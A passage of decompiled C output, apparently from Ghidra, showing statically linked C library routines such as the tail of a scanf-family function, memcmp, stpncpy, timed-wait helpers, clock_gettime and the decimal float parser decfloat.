              if (plVar20 == (longdouble *)0x0) goto LAB_001111ee;
              uVar26 = 0;
              while( true ) {
                local_178 = plVar20;
                pbVar16 = (byte *)__s->_IO_read_ptr;
                if (pbVar16 == (byte *)__s->__pad5) {
                  uVar14 = __shgetc(__s);
                }
                else {
                  __s->_IO_read_ptr = (char *)(pbVar16 + 1);
                  uVar14 = (uint)*pbVar16;
                }
                if ((&local_148)[(int)(uVar14 + 1)] == '\0') break;
                uVar2 = uVar26 + 1;
                *(char *)((long)local_178 + uVar26) = (char)uVar14;
                uVar26 = uVar2;
                plVar20 = local_178;
                if (uVar28 == uVar2) {
                  uVar28 = uVar28 * 2 + 1;
                  plVar20 = (longdouble *)realloc(local_178,uVar28);
                  if (plVar20 == (longdouble *)0x0) {
                    if (iVar27 == 0) {
                      iVar27 = -1;
                    }
                    local_180 = (longdouble *)0x0;
                    goto LAB_001105a6;
                  }
                }
              }
              local_180 = (longdouble *)0x0;
            }
            else if (local_190 == (longdouble *)0x0) {
              do {
                pbVar16 = (byte *)__s->_IO_read_ptr;
                if (pbVar16 == (byte *)__s->__pad5) {
                  uVar14 = __shgetc(__s);
                }
                else {
                  __s->_IO_read_ptr = (char *)(pbVar16 + 1);
                  uVar14 = (uint)*pbVar16;
                }
              } while ((&local_148)[(int)(uVar14 + 1)] != '\0');
              local_180 = (longdouble *)0x0;
              uVar26 = 0;
              local_178 = (longdouble *)0x0;
            }
            else {
              uVar26 = 0;
              while( true ) {
                pbVar16 = (byte *)__s->_IO_read_ptr;
                if (pbVar16 == (byte *)__s->__pad5) {
                  uVar14 = __shgetc(__s);
                }
                else {
                  __s->_IO_read_ptr = (char *)(pbVar16 + 1);
                  uVar14 = (uint)*pbVar16;
                }
                if ((&local_148)[(int)(uVar14 + 1)] == '\0') break;
                *(char *)((long)local_190 + uVar26) = (char)uVar14;
                uVar26 = uVar26 + 1;
              }
              local_180 = (longdouble *)0x0;
              local_178 = local_190;
            }
LAB_00110e7a:
            pcVar17 = __s->_IO_read_ptr;
            lVar9._0_4_ = __s->_mode;
            lVar9._4_1_ = __s->_unused2[0];
            lVar9._5_1_ = __s->_unused2[1];
            lVar9._6_1_ = __s->_unused2[2];
            lVar9._7_1_ = __s->_unused2[3];
            if (-1 < lVar9) {
              pcVar17 = pcVar17 + -1;
              __s->_IO_read_ptr = pcVar17;
            }
            pcVar17 = pcVar17 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
            if (pcVar17 != (char *)0x0) {
              if (bVar11 == 99) {
                if ((char *)(long)iVar24 != pcVar17) goto LAB_0011059a;
                if (bVar10) {
                  plVar20 = local_180;
                  if (local_184 != 1) {
                    plVar20 = local_178;
                  }
                  *(longdouble **)local_190 = plVar20;
                  pcVar32 = __s->_IO_read_ptr +
                            (long)(pcVar32 +
                                  (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
                  goto LAB_001108e0;
                }
              }
              else {
                if (bVar10) {
                  if (local_184 == 1) {
                    *(longdouble **)local_190 = local_180;
                  }
                  else {
                    *(longdouble **)local_190 = local_178;
                  }
                }
                if (local_180 != (longdouble *)0x0) {
                  *(float *)((long)local_180 + uVar26 * 4) = 0.0;
                }
                if (local_178 == (longdouble *)0x0) goto switchD_001107a8_caseD_42;
                *(undefined1 *)((long)local_178 + uVar26) = 0;
                pcVar17 = __s->_IO_read_ptr +
                          (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
              }
LAB_001108cf:
              pcVar32 = pcVar32 + (long)pcVar17;
              if (local_190 != (longdouble *)0x0) goto LAB_001108e0;
              goto switchD_00110cd2_caseD_2;
            }
            goto LAB_0011059a;
          }
          local_180 = local_190;
          if ((!bVar33 || !bVar34) ||
             (local_180 = (longdouble *)malloc(uVar28 * 4), local_180 != (longdouble *)0x0)) {
            uVar26 = 0;
            local_150.__count = 0;
            local_150.__value = (_union_27)0x0;
LAB_00110f66:
            pbVar16 = (byte *)__s->_IO_read_ptr;
            if (pbVar16 == (byte *)__s->__pad5) goto LAB_00111019;
LAB_00110f77:
            __s->_IO_read_ptr = (char *)(pbVar16 + 1);
            uVar14 = (uint)*pbVar16;
            do {
              if ((&local_148)[(int)(uVar14 + 1)] == '\0') {
                iVar15 = mbsinit(&local_150);
                if (iVar15 == 0) {
LAB_001110d0:
                  local_178 = (longdouble *)0x0;
                  goto LAB_00110590;
                }
                local_178 = (longdouble *)0x0;
                goto LAB_00110e7a;
              }
              local_155 = (char)uVar14;
              sVar19 = mbrtowc((wchar_t *)&local_154,&local_155,1,&local_150);
              if (sVar19 == 0xfffffffffffffffe) goto LAB_00110f66;
              if (sVar19 == 0xffffffffffffffff) goto LAB_001110d0;
              if (local_180 != (longdouble *)0x0) {
                *(float *)((long)local_180 + uVar26 * 4) = local_154;
                uVar26 = uVar26 + 1;
              }
              if ((uVar26 != uVar28) || (!bVar33 || !bVar34)) goto LAB_00110f66;
              uVar28 = uVar28 * 2 + 1;
              plVar20 = (longdouble *)realloc(local_180);
              if (plVar20 == (longdouble *)0x0) goto LAB_001111f8;
              pbVar16 = (byte *)__s->_IO_read_ptr;
              local_180 = plVar20;
              if (pbVar16 != (byte *)__s->__pad5) goto LAB_00110f77;
LAB_00111019:
              uVar14 = __shgetc(__s);
            } while( true );
          }
LAB_001111ee:
          local_180 = (longdouble *)0x0;
LAB_001111f8:
          if (iVar27 == 0) {
            iVar27 = -1;
          }
          local_178 = (longdouble *)0x0;
          goto LAB_001105a6;
        case 100:
        case 0x75:
          uVar29 = 10;
          break;
        case 0x69:
          dVar18 = (double)__intscan(__s,0,0,0xffffffffffffffff);
          pcVar17 = __s->_IO_read_ptr + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
          in_ST0 = lVar36;
          goto joined_r0x00110c48;
        case 0x6f:
          uVar29 = 8;
        }
        dVar18 = (double)__intscan(__s,uVar29,0,0xffffffffffffffff);
        pcVar17 = __s->_IO_read_ptr + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end);
        in_ST0 = lVar36;
joined_r0x00110c48:
        if (pcVar17 == (char *)0x0) {
LAB_0011059a:
          if (bVar10) {
LAB_001105a6:
            free(local_178);
            free(local_180);
          }
          break;
        }
LAB_00110b7d:
        if (local_190 == (longdouble *)0x0) {
LAB_00110d4b:
          pcVar32 = pcVar32 + (long)pcVar17;
        }
        else {
          switch(local_184) {
          case 0:
            *(float *)local_190 = SUB84(dVar18,0);
            pcVar32 = __s->_IO_read_ptr +
                      (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
            break;
          case 1:
          case 3:
            *(double *)local_190 = dVar18;
            pcVar32 = __s->_IO_read_ptr +
                      (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
            break;
          default:
switchD_00110ba7_caseD_2:
            pcVar32 = pcVar32 + (long)pcVar17;
            break;
          case -2:
            *(char *)local_190 = SUB81(dVar18,0);
            pcVar32 = __s->_IO_read_ptr +
                      (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
            break;
          case -1:
            *(short *)local_190 = SUB82(dVar18,0);
            pcVar32 = __s->_IO_read_ptr +
                      (long)(pcVar32 + (*(long *)(__s->_unused2 + 4) - (long)__s->_IO_save_end));
          }
LAB_001108e0:
          iVar27 = iVar27 + 1;
        }
      }
switchD_00110cd2_caseD_2:
      bVar11 = pbVar25[1];
      __format = (char *)(pbVar25 + 1);
    } while (bVar11 != 0);
  }
  else {
    iVar12 = __lockfile();
    if (__s->_IO_read_ptr == (char *)0x0) {
      iVar27 = -1;
      __toread(__s);
      if (__s->_IO_read_ptr != (char *)0x0) goto LAB_001105d3;
    }
    else {
LAB_001105d3:
      bVar11 = *__format;
      if (bVar11 != 0) goto LAB_00110315;
      iVar27 = 0;
    }
  }
  if (iVar12 != 0) {
    __unlockfile(__s);
  }
LAB_001103a9:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar27;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: memcmp @ 00111360
// ---------------------------------------------------------

int memcmp(void *__s1,void *__s2,size_t __n)

{
  if (__n != 0) {
    do {
                    /* WARNING: Load size is inaccurate */
                    /* WARNING: Load size is inaccurate */
      if (*__s1 != *__s2) {
                    /* WARNING: Load size is inaccurate */
                    /* WARNING: Load size is inaccurate */
        return (uint)*__s1 - (uint)*__s2;
      }
      __s1 = (void *)((long)__s1 + 1);
      __s2 = (void *)((long)__s2 + 1);
      __n = __n - 1;
    } while (__n != 0);
  }
  return 0;
}


// ---------------------------------------------------------
// Function: stpncpy @ 001113c0
// ---------------------------------------------------------

char * stpncpy(char *__dest,char *__src,size_t __n)

{
  ulong uVar1;
  
  if ((((uint)__dest ^ (uint)__src) & 7) == 0) {
    for (; ((ulong)__src & 7) != 0; __src = (char *)((long)__src + 1)) {
      if (__n == 0) goto LAB_001114b8;
      uVar1 = *(ulong *)__src;
      *__dest = (char)uVar1;
      if ((char)uVar1 == '\0') goto LAB_00111439;
      __n = __n - 1;
      __dest = (char *)((long)__dest + 1);
    }
    if (__n == 0) goto LAB_001114b8;
LAB_00111439:
    if ((char)*(ulong *)__src == '\0') goto LAB_001113f7;
    if (7 < __n) {
      do {
        uVar1 = *(ulong *)__src;
        if ((uVar1 + 0xfefefefefefefeff & ~uVar1 & 0x8080808080808080) != 0) goto LAB_001113ee;
        __n = __n - 8;
        *(ulong *)__dest = uVar1;
        __src = (char *)((long)__src + 8);
        __dest = (char *)((long)__dest + 8);
      } while (7 < __n);
      goto LAB_001113cf;
    }
  }
  else {
LAB_001113cf:
    if (__n == 0) {
LAB_001114b8:
      memset(__dest,0,__n);
      return (char *)(ulong *)__dest;
    }
  }
LAB_001113ee:
  do {
    uVar1 = *(ulong *)__src;
    *__dest = (char)uVar1;
    if ((char)uVar1 == '\0') break;
    __src = (char *)((long)__src + 1);
    __dest = (char *)((long)__dest + 1);
    __n = __n - 1;
  } while (__n != 0);
LAB_001113f7:
  memset(__dest,0,__n);
  return (char *)(ulong *)__dest;
}


// ---------------------------------------------------------
// Function: __timedwait_cp @ 001114d0
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

long __timedwait_cp(undefined8 param_1,int param_2,clockid_t param_3,long *param_4,int param_5)

{
  int iVar1;
  long lVar2;
  timespec *__tp;
  long in_FS_OFFSET;
  long lVar3;
  timespec local_28;
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_4 == (long *)0x0) {
    __tp = (timespec *)0x0;
LAB_0011156b:
    iVar1 = __syscall_cp(0xca,param_1,(ulong)(param_5 != 0) << 7,(long)param_2,__tp,0,0);
    if (iVar1 == -0x26) {
      iVar1 = __syscall_cp(0xca,param_1,0,(long)param_2,__tp,0,0);
    }
    if (iVar1 == -4) {
      lVar2 = (ulong)(__eintr_valid_flag != 0) << 2;
      goto LAB_001115c6;
    }
    if (iVar1 != -0x6e) {
      lVar2 = 0;
      if (iVar1 == -0x7d) {
        lVar2 = 0x7d;
      }
      goto LAB_001115c6;
    }
LAB_001115f5:
    lVar2 = 0x6e;
  }
  else {
    if ((ulong)param_4[1] < 1000000000) {
      __tp = &local_28;
      iVar1 = clock_gettime(param_3,__tp);
      if (iVar1 == 0) {
        lVar3 = *param_4 - local_28.tv_sec;
        local_28.tv_nsec = param_4[1] - local_28.tv_nsec;
        lVar2 = lVar3;
        if (local_28.tv_nsec < 0) {
          lVar2 = lVar3 + _DAT_00115420;
          local_28.tv_nsec = local_28.tv_nsec + _UNK_00115428;
          lVar3 = (*param_4 - local_28.tv_sec) + -1;
        }
        local_28.tv_sec = lVar2;
        if (-1 < lVar3) goto LAB_0011156b;
        goto LAB_001115f5;
      }
    }
    lVar2 = 0x16;
  }
LAB_001115c6:
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return lVar2;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __timedwait @ 00111680
// ---------------------------------------------------------

undefined4
__timedwait(undefined8 param_1,undefined4 param_2,undefined4 param_3,undefined8 param_4,
           undefined4 param_5)

{
  undefined4 uVar1;
  long in_FS_OFFSET;
  int local_24;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  pthread_setcancelstate(1,&local_24);
  uVar1 = __timedwait_cp(param_1,param_2,param_3,param_4,param_5);
  pthread_setcancelstate(local_24,(int *)0x0);
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return uVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: __wait @ 00111700
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00111790) */

void __wait(int *param_1,int *param_2,int param_3)

{
  int iVar1;
  
  iVar1 = 100;
  if (param_2 == (int *)0x0) {
    do {
      if (*param_1 != param_3) {
        return;
      }
      iVar1 = iVar1 + -1;
    } while (iVar1 != 0);
  }
  else {
    do {
      if (*param_2 != 0) break;
      if (param_3 != *param_1) {
        return;
      }
      iVar1 = iVar1 + -1;
    } while (iVar1 != 0);
    LOCK();
    *param_2 = *param_2 + 1;
    UNLOCK();
  }
  while (*param_1 == param_3) {
    syscall();
  }
  if (param_2 != (int *)0x0) {
    LOCK();
    *param_2 = *param_2 + -1;
    UNLOCK();
  }
  return;
}


// ---------------------------------------------------------
// Function: pthread_setcancelstate @ 001117b0
// ---------------------------------------------------------

int pthread_setcancelstate(int __state,int *__oldstate)

{
  long lVar1;
  int iVar2;
  long *in_FS_OFFSET;
  
  iVar2 = 0x16;
  if ((uint)__state < 3) {
    lVar1 = *in_FS_OFFSET;
    if (__oldstate != (int *)0x0) {
      *__oldstate = (uint)*(byte *)(lVar1 + 0x40);
    }
    *(char *)(lVar1 + 0x40) = (char)__state;
    iVar2 = 0;
  }
  return iVar2;
}


// ---------------------------------------------------------
// Function: __set_thread_area @ 001117d5
// ---------------------------------------------------------

undefined8 __set_thread_area(void)

{
  syscall();
  return 0x9e;
}


// ---------------------------------------------------------
// Function: cgt_init @ 001117f0
// ---------------------------------------------------------

undefined8 cgt_init(undefined4 param_1,undefined8 param_2)

{
  code *pcVar1;
  code *UNRECOVERED_JUMPTABLE;
  undefined8 uVar2;
  
  UNRECOVERED_JUMPTABLE = (code *)__vdsosym("LINUX_2.6","__vdso_clock_gettime");
  LOCK();
  pcVar1 = UNRECOVERED_JUMPTABLE;
  if ((code *)vdso_func != cgt_init) {
    pcVar1 = (code *)vdso_func;
  }
  vdso_func = pcVar1;
  UNLOCK();
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return 0xffffffda;
  }
                    /* WARNING: Could not recover jumptable at 0x00111831. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  uVar2 = (*UNRECOVERED_JUMPTABLE)(param_1,param_2);
  return uVar2;
}


// ---------------------------------------------------------
// Function: clock_gettime @ 00111840
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00111874) */
/* WARNING: Removing unreachable block (ram,0x00111898) */

int clock_gettime(clockid_t __clock_id,timespec *__tp)

{
  int iVar1;
  
  if (vdso_func != (undefined *)0x0) {
    iVar1 = (*(code *)vdso_func)();
    if (iVar1 == 0) {
      return 0;
    }
    if (iVar1 == -0x16) {
      iVar1 = __syscall_ret(0xffffffffffffffea);
      return iVar1;
    }
  }
  syscall();
  iVar1 = __syscall_ret(0xe4,__tp);
  return iVar1;
}


// ---------------------------------------------------------
// Function: nanosleep @ 001118d0
// ---------------------------------------------------------

int nanosleep(timespec *__requested_time,timespec *__remaining)

{
  int iVar1;
  
  iVar1 = clock_nanosleep(0,0,__requested_time,__remaining);
  iVar1 = __syscall_ret((long)-iVar1);
  return iVar1;
}


// ---------------------------------------------------------
// Function: _exit @ 00111900
// ---------------------------------------------------------

void _exit(int __status)

{
  int extraout_EDX;
  undefined8 in_RSI;
  
  _Exit(__status);
  syscall();
  __syscall_ret(8,in_RSI,(long)extraout_EDX);
  return;
}


// ---------------------------------------------------------
// Function: lseek @ 00111910
// ---------------------------------------------------------

__off_t lseek(int __fd,__off_t __offset,int __whence)

{
  __off_t _Var1;
  
  syscall();
  _Var1 = __syscall_ret(8,__offset,(long)__whence);
  return _Var1;
}


// ---------------------------------------------------------
// Function: pipe @ 00111930
// ---------------------------------------------------------

int pipe(int *__pipedes)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(0x16);
  return iVar1;
}


// ---------------------------------------------------------
// Function: read @ 00111950
// ---------------------------------------------------------

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  undefined8 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0,(long)__fd,__buf,__nbytes,0,0,0);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}


// ---------------------------------------------------------
// Function: scanexp @ 00111980
// ---------------------------------------------------------

long scanexp(long param_1,int param_2)

{
  byte *pbVar1;
  uint uVar2;
  ulong uVar3;
  int iVar4;
  long lVar5;
  bool bVar6;
  
  pbVar1 = *(byte **)(param_1 + 8);
  if (pbVar1 == *(byte **)(param_1 + 0xb8)) {
    uVar2 = __shgetc();
    uVar3 = (ulong)uVar2;
  }
  else {
    *(byte **)(param_1 + 8) = pbVar1 + 1;
    uVar3 = (ulong)*pbVar1;
  }
  iVar4 = (int)uVar3;
  if ((iVar4 - 0x2bU & 0xfffffffd) == 0) {
    pbVar1 = *(byte **)(param_1 + 8);
    if (pbVar1 == *(byte **)(param_1 + 0xb8)) {
      uVar2 = __shgetc(param_1);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar1 + 1;
      uVar2 = (uint)*pbVar1;
    }
    if (uVar2 - 0x30 < 10) {
      bVar6 = iVar4 == 0x2d;
      uVar3 = (ulong)uVar2;
LAB_001119fe:
      iVar4 = 0;
      do {
        iVar4 = (int)uVar3 + -0x30 + iVar4 * 10;
        pbVar1 = *(byte **)(param_1 + 8);
        if (pbVar1 == *(byte **)(param_1 + 0xb8)) {
          uVar2 = __shgetc(param_1);
          uVar3 = (ulong)(int)uVar2;
        }
        else {
          *(byte **)(param_1 + 8) = pbVar1 + 1;
          uVar3 = (ulong)*pbVar1;
          uVar2 = (uint)*pbVar1;
        }
      } while ((uVar2 - 0x30 < 10) && (iVar4 < 0xccccccc));
      lVar5 = (long)iVar4;
      if (uVar2 - 0x30 < 10) {
        do {
          lVar5 = (uVar3 - 0x30) + lVar5 * 10;
          pbVar1 = *(byte **)(param_1 + 8);
          if (pbVar1 == *(byte **)(param_1 + 0xb8)) {
            uVar2 = __shgetc(param_1);
            uVar3 = (ulong)(int)uVar2;
          }
          else {
            *(byte **)(param_1 + 8) = pbVar1 + 1;
            uVar3 = (ulong)*pbVar1;
            uVar2 = (uint)*pbVar1;
          }
          uVar2 = uVar2 - 0x30;
          if (9 < uVar2) goto LAB_00111ab0;
        } while (lVar5 < 0x147ae147ae147ae);
        for (; uVar2 < 10; uVar2 = uVar2 - 0x30) {
          pbVar1 = *(byte **)(param_1 + 8);
          if (pbVar1 == *(byte **)(param_1 + 0xb8)) {
            uVar2 = __shgetc(param_1);
          }
          else {
            *(byte **)(param_1 + 8) = pbVar1 + 1;
            uVar2 = (uint)*pbVar1;
          }
        }
      }
LAB_00111ab0:
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
      if (bVar6) {
        lVar5 = -lVar5;
      }
      return lVar5;
    }
    if (param_2 != 0) {
      if (*(long *)(param_1 + 0xc0) < 0) {
        return -0x8000000000000000;
      }
      lVar5 = *(long *)(param_1 + 8) + -1;
      goto LAB_00111b26;
    }
  }
  else if (iVar4 - 0x30U < 10) {
    bVar6 = false;
    goto LAB_001119fe;
  }
  if (*(long *)(param_1 + 0xc0) < 0) {
    return -0x8000000000000000;
  }
  lVar5 = *(long *)(param_1 + 8);
LAB_00111b26:
  *(long *)(param_1 + 8) = lVar5 + -1;
  return -0x8000000000000000;
}


// ---------------------------------------------------------
// Function: decfloat @ 00111bc0
// ---------------------------------------------------------

/* WARNING: Globals starting with '_' overlap smaller symbols at the same address */

void decfloat(long param_1,uint param_2,int param_3,int param_4,int param_5,int param_6)

{
  bool bVar1;
  uint uVar2;
  uint uVar3;
  byte *pbVar4;
  ulong uVar5;
  int *piVar6;
  uint *puVar7;
  long lVar8;
  sbyte sVar9;
  int iVar10;
  uint *puVar11;
  uint uVar12;
  undefined8 uVar13;
  ulong uVar14;
  ulong uVar15;
  uint uVar16;
  uint uVar17;
  int __n;
  int iVar18;
  uint uVar19;
  int iVar20;
  uint uVar21;
  ulong uVar22;
  long in_FS_OFFSET;
  longdouble in_ST0;
  longdouble lVar23;
  longdouble lVar24;
  longdouble in_ST1;
  longdouble in_ST2;
  longdouble in_ST3;
  undefined1 auVar25 [16];
  int local_2058;
  uint local_2048 [2044];
  uint local_58;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar13 = 0;
  if (param_2 != 0x30) {
    uVar5 = (ulong)param_2;
    if (param_2 == 0x2e) {
      iVar18 = 0;
      goto LAB_00111fc0;
    }
    uVar17 = param_2 - 0x30;
    local_2048[0] = 0;
    bVar1 = false;
    iVar18 = 0;
    uVar15 = 0;
    if (uVar17 < 10) goto LAB_00111c7b;
LAB_00111d97:
    if (-1 < (int)param_2) {
LAB_0011205b:
      if (-1 < *(long *)(param_1 + 0xc0)) {
        *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
      }
    }
    piVar6 = __errno_location();
    *piVar6 = 0x16;
LAB_00111daa:
    __shlim(param_1,0);
    goto LAB_00111db6;
  }
  do {
    while (pbVar4 = *(byte **)(param_1 + 8), pbVar4 != *(byte **)(param_1 + 0xb8)) {
      *(byte **)(param_1 + 8) = pbVar4 + 1;
      auVar25._1_7_ = 0;
      auVar25[0] = *pbVar4;
      auVar25._8_8_ = pbVar4 + 1;
      if (*pbVar4 != 0x30) goto LAB_00111c50;
    }
    auVar25 = __shgetc(param_1);
  } while (auVar25._0_4_ == 0x30);
LAB_00111c50:
  uVar13 = auVar25._8_8_;
  uVar5 = auVar25._0_8_;
  iVar18 = 1;
  param_2 = auVar25._0_4_;
  if (param_2 == 0x2e) {
LAB_00111fc0:
    pbVar4 = *(byte **)(param_1 + 8);
    if (pbVar4 == *(byte **)(param_1 + 0xb8)) {
      uVar5 = __shgetc(param_1,iVar18,uVar13);
    }
    else {
      *(byte **)(param_1 + 8) = pbVar4 + 1;
      uVar5 = (ulong)*pbVar4;
    }
    param_2 = (uint)uVar5;
    if (param_2 == 0x30) {
      uVar15 = 0;
      do {
        pbVar4 = *(byte **)(param_1 + 8);
        uVar15 = uVar15 - 1;
        if (pbVar4 == *(byte **)(param_1 + 0xb8)) {
          uVar5 = __shgetc(param_1);
        }
        else {
          *(byte **)(param_1 + 8) = pbVar4 + 1;
          uVar5 = (ulong)*pbVar4;
        }
        param_2 = (uint)uVar5;
      } while (param_2 == 0x30);
      local_2048[0] = 0;
      uVar17 = param_2 - 0x30;
      if ((param_2 == 0x2e) || (uVar17 < 10)) {
        bVar1 = true;
        iVar18 = 1;
        goto LAB_00111c7b;
      }
      goto LAB_00111dfd;
    }
    uVar17 = param_2 - 0x30;
    local_2048[0] = 0;
    if ((uVar17 < 10) || (param_2 == 0x2e)) {
      bVar1 = true;
      uVar15 = 0;
LAB_00111c7b:
      local_2048[0] = 0;
      uVar14 = 0;
      uVar22 = 0;
      uVar21 = 0;
      iVar20 = 0;
LAB_00111c90:
      iVar10 = (int)uVar5;
      uVar5 = uVar15;
      if (iVar10 == 0x2e) goto LAB_00111d1c;
      uVar22 = uVar22 + 1;
      if ((int)uVar21 < 0x7fd) {
        if (iVar10 != 0x30) {
          uVar14 = uVar22 & 0xffffffff;
        }
        if (iVar20 == 0) {
          local_2048[(int)uVar21] = uVar17;
          iVar18 = 1;
          iVar20 = 1;
        }
        else {
          iVar20 = iVar20 + 1;
          iVar18 = 1;
          local_2048[(int)uVar21] = uVar17 + local_2048[(int)uVar21] * 10;
          if (iVar20 == 9) {
            uVar21 = uVar21 + 1;
            iVar18 = 1;
            iVar20 = 0;
          }
        }
      }
      else if (iVar10 != 0x30) {
        local_58 = local_58 | 1;
        uVar14 = 0x47dc;
      }
      pbVar4 = *(byte **)(param_1 + 8);
      if (pbVar4 == *(byte **)(param_1 + 0xb8)) goto LAB_00111d3b;
      do {
        *(byte **)(param_1 + 8) = pbVar4 + 1;
        uVar5 = (ulong)*pbVar4;
        while( true ) {
          iVar10 = (int)uVar14;
          param_2 = (uint)uVar5;
          uVar17 = param_2 - 0x30;
          if (uVar17 < 10) goto LAB_00111c90;
          uVar5 = uVar15;
          if (param_2 != 0x2e) {
            if (!bVar1) {
              uVar15 = uVar22;
            }
            goto LAB_00111d93;
          }
LAB_00111d1c:
          uVar15 = uVar22;
          iVar10 = (int)uVar14;
          if (bVar1) {
            if (iVar18 != 0) goto LAB_00111e22;
            goto LAB_0011205b;
          }
          pbVar4 = *(byte **)(param_1 + 8);
          bVar1 = true;
          uVar22 = uVar15;
          if (pbVar4 != *(byte **)(param_1 + 0xb8)) break;
LAB_00111d3b:
          uVar5 = __shgetc(param_1);
        }
      } while( true );
    }
    iVar10 = 0;
    uVar22 = 0;
    uVar21 = 0;
    iVar20 = 0;
    uVar15 = 0;
LAB_00111d93:
    uVar5 = uVar15;
    uVar15 = uVar22;
    if (iVar18 == 0) goto LAB_00111d97;
  }
  else {
    uVar17 = param_2 - 0x30;
    local_2048[0] = 0;
    bVar1 = false;
    uVar15 = 0;
    iVar18 = 1;
    if (uVar17 < 10) goto LAB_00111c7b;
LAB_00111dfd:
    local_2048[0] = 0;
    iVar10 = 0;
    iVar20 = 0;
    uVar21 = 0;
    uVar5 = uVar15;
    uVar15 = 0;
  }
  if ((param_2 | 0x20) == 0x65) {
    lVar8 = scanexp(param_1);
    if (lVar8 == -0x8000000000000000) {
      if (param_6 == 0) goto LAB_00111daa;
      goto LAB_00111e22;
    }
    uVar5 = uVar5 + lVar8;
  }
  else if (-1 < (int)param_2) {
LAB_00111e22:
    if (-1 < *(long *)(param_1 + 0xc0)) {
      *(long *)(param_1 + 8) = *(long *)(param_1 + 8) + -1;
    }
  }
  if ((local_2048[0] == 0) ||
     (((uVar15 == uVar5 && ((long)uVar15 < 10)) &&
      ((0x1e < param_3 || (local_2048[0] >> ((byte)param_3 & 0x1f) == 0)))))) goto LAB_00111db6;
  if ((long)-(param_4 / 2) < (long)uVar5) {
    piVar6 = __errno_location();
    *piVar6 = 0x22;
    goto LAB_00111db6;
  }
  if ((long)uVar5 < (long)(param_4 + -0x80)) {
    piVar6 = __errno_location();
    *piVar6 = 0x22;
    goto LAB_00111db6;
  }
  if (iVar20 != 0) {
    if (iVar20 < 9) {
      uVar17 = local_2048[(int)uVar21];
      do {
        iVar20 = iVar20 + 1;
        uVar17 = uVar17 * 10;
      } while (iVar20 != 9);
      local_2048[(int)uVar21] = uVar17;
    }
    uVar21 = uVar21 + 1;
  }
  iVar20 = (int)uVar5;
  uVar5 = uVar5 & 0xffffffff;
  iVar18 = 8;
  if (iVar20 < 9) {
    iVar18 = iVar20;
  }
  if (((iVar10 <= iVar18) && (iVar20 < 0x12)) &&
     ((iVar20 == 9 ||
      (((iVar20 < 9 || (iVar18 = (iVar20 + -9) * -3 + param_3, 0x1e < iVar18)) ||
       (local_2048[0] >> ((byte)iVar18 & 0x1f) == 0)))))) goto LAB_00111db6;
  puVar11 = local_2048;
  puVar7 = puVar11 + (int)(uVar21 - 1);
  uVar17 = uVar21 - 1;
  while (uVar19 = *puVar7, puVar7 = puVar7 + -1, uVar19 == 0) {
    uVar21 = uVar17;
    uVar17 = uVar17 - 1;
  }
  uVar17 = iVar20 % 9;
  if (uVar17 != 0) {
    uVar19 = uVar17;
    if (iVar20 < 0) {
      uVar19 = uVar17 + 9;
    }
    if (uVar21 == 0) {
      uVar17 = 0;
    }
    else {
      uVar17 = 0;
      uVar16 = 0;
      uVar3 = *(uint *)(p10s_1 + (long)(int)(8 - uVar19) * 4);
      uVar2 = 0;
      do {
        uVar12 = (*puVar11 % uVar3) * (int)(1000000000 / (long)(int)uVar3);
        uVar2 = *puVar11 / uVar3 + uVar2;
        *puVar11 = uVar2;
        if ((uVar17 == uVar16) && (uVar2 == 0)) {
          uVar5 = (ulong)((int)uVar5 - 9);
          uVar17 = uVar17 + 1 & 0x7ff;
        }
        iVar20 = (int)uVar5;
        uVar16 = uVar16 + 1;
        puVar11 = puVar11 + 1;
        uVar2 = uVar12;
      } while (uVar21 != uVar16);
      if (uVar12 != 0) {
        lVar8 = (long)(int)uVar21;
        uVar21 = uVar21 + 1;
        local_2048[lVar8] = uVar12;
      }
    }
    uVar5 = (ulong)((iVar20 - uVar19) + 9);
  }
  iVar18 = 0;
LAB_001120e0:
  iVar10 = (int)uVar5;
  if (iVar10 < 0x1b) goto LAB_001120fe;
  if (iVar10 == 0x1b) {
    while (local_2048[(int)uVar17] < 0x12) {
LAB_001120fe:
      uVar19 = uVar21 - 1;
      do {
        iVar18 = iVar18 + -0x1d;
        uVar15 = 0;
        uVar3 = uVar19 & 0x7ff;
        while( true ) {
          while( true ) {
            uVar2 = uVar3;
            uVar22 = (ulong)local_2048[(int)uVar2] * 0x20000000 + uVar15;
            uVar15 = 0;
            if (1000000000 < uVar22) {
              uVar15 = uVar22 / 1000000000 & 0xffffffff;
              uVar22 = uVar22 % 1000000000;
            }
            local_2048[(int)uVar2] = (uint)uVar22;
            uVar3 = uVar19 & 0x7ff;
            if (uVar3 == uVar2) break;
